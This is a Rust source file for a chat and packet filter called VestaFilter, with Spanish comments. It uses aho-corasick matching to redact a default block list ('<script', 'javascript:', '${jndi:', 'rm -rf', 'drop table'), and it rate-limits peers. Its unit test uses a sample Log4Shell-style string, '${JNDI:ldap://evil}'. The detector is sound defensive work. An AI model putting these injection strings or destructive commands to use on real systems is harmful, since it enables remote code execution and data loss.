use aho_corasick::{AhoCorasick, AhoCorasickBuilder, MatchKind};
use std::collections::HashMap;
use std::net::SocketAddr;
use std::time::{Duration, Instant};

/// Filtro Vesta multi-patrón con `aho-corasick` + protección anti-flood de paquetes y chat.
pub struct VestaFilter {
    automaton: Option<AhoCorasick>,
    patterns: Vec<String>,
    peer_windows: HashMap<SocketAddr, (Instant, u32)>,
    max_msgs_per_window: u32,
    window: Duration,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct VestaScanResult {
    pub allowed: bool,
    pub redacted: String,
    pub matched_patterns: Vec<String>,
    pub rate_limited: bool,
}

impl Default for VestaFilter {
    fn default() -> Self {
        Self::with_patterns(&[
            "<script",
            "javascript:",
            "${jndi:",
            "rm -rf",
            "drop table",
            "crashme",
            "\x00",
        ])
    }
}

impl VestaFilter {
    pub fn with_patterns(raw_patterns: &[&str]) -> Self {
        let patterns: Vec<String> = raw_patterns
            .iter()
            .map(|p| p.trim().to_string())
            .filter(|p| !p.is_empty())
            .collect();
        let automaton = AhoCorasickBuilder::new()
            .ascii_case_insensitive(true)
            .match_kind(MatchKind::LeftmostFirst)
            .build(&patterns)
            .ok();
        Self {
            automaton,
            patterns,
            peer_windows: HashMap::new(),
            max_msgs_per_window: 12,
            window: Duration::from_secs(5),
        }
    }

    pub fn pattern_count(&self) -> usize {
        self.patterns.len()
    }

    pub fn check_rate_limit(&mut self, peer: SocketAddr) -> bool {
        let now = Instant::now();
        let entry = self.peer_windows.entry(peer).or_insert((now, 0));
        if now.duration_since(entry.0) >= self.window {
            *entry = (now, 1);
            return true;
        }
        entry.1 = entry.1.saturating_add(1);
        entry.1 <= self.max_msgs_per_window
    }

    pub fn inspect_text(&mut self, peer: Option<SocketAddr>, input: &str) -> VestaScanResult {
        if let Some(addr) = peer {
            if !self.check_rate_limit(addr) {
                return VestaScanResult {
                    allowed: false,
                    redacted: String::new(),
                    matched_patterns: vec!["rate_limit".to_string()],
                    rate_limited: true,
                };
            }
        }
        if input.len() > 1024 {
            return VestaScanResult {
                allowed: false,
                redacted: String::new(),
                matched_patterns: vec!["oversized_payload".to_string()],
                rate_limited: false,
            };
        }

        let mut matched = Vec::new();
        let mut ranges = Vec::new();
        if let Some(ref ac) = self.automaton {
            for mat in ac.find_iter(input) {
                let pat = self.patterns[mat.pattern().as_usize()].clone();
                if !matched.contains(&pat) {
                    matched.push(pat);
                }
                ranges.push((mat.start(), mat.end()));
            }
        } else {
            let lower = input.to_ascii_lowercase();
            for pat in &self.patterns {
                let lp = pat.to_ascii_lowercase();
                if let Some(idx) = lower.find(&lp) {
                    if !matched.contains(pat) {
                        matched.push(pat.clone());
                    }
                    ranges.push((idx, idx + lp.len()));
                }
            }
        }
        if matched.is_empty() {
            return VestaScanResult {
                allowed: true,
                redacted: input.to_string(),
                matched_patterns: matched,
                rate_limited: false,
            };
        }

        let mut out = String::with_capacity(input.len());
        let mut cursor = 0usize;
        for (start, end) in ranges {
            if start > cursor {
                out.push_str(&input[cursor..start]);
            }
            if start >= cursor {
                out.push_str("***");
                cursor = end;
            }
        }
        if cursor < input.len() {
            out.push_str(&input[cursor..]);
        }

        VestaScanResult {
            allowed: false,
            redacted: out,
            matched_patterns: matched,
            rate_limited: false,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn vesta_detects_patterns_redacts_and_enforces_rate_limit() {
        let mut vesta = VestaFilter::default();
        let peer: SocketAddr = "127.0.0.1:41234".parse().unwrap();

        let ok = vesta.inspect_text(Some(peer), "hola equipo vamos a minar");
        assert!(ok.allowed);
        assert_eq!(ok.redacted, "hola equipo vamos a minar");

        let bad = vesta.inspect_text(Some(peer), "mira ${JNDI:ldap://evil}");
        assert!(!bad.allowed);
        assert_eq!(bad.matched_patterns, vec!["${jndi:".to_string()]);
        assert!(bad.redacted.contains("***"));

        for _ in 0..10 {
            let _ = vesta.inspect_text(Some(peer), "msg");
        }
        let flooded = vesta.inspect_text(Some(peer), "spam");
        assert!(!flooded.allowed);
        assert!(flooded.rate_limited);
    }
}
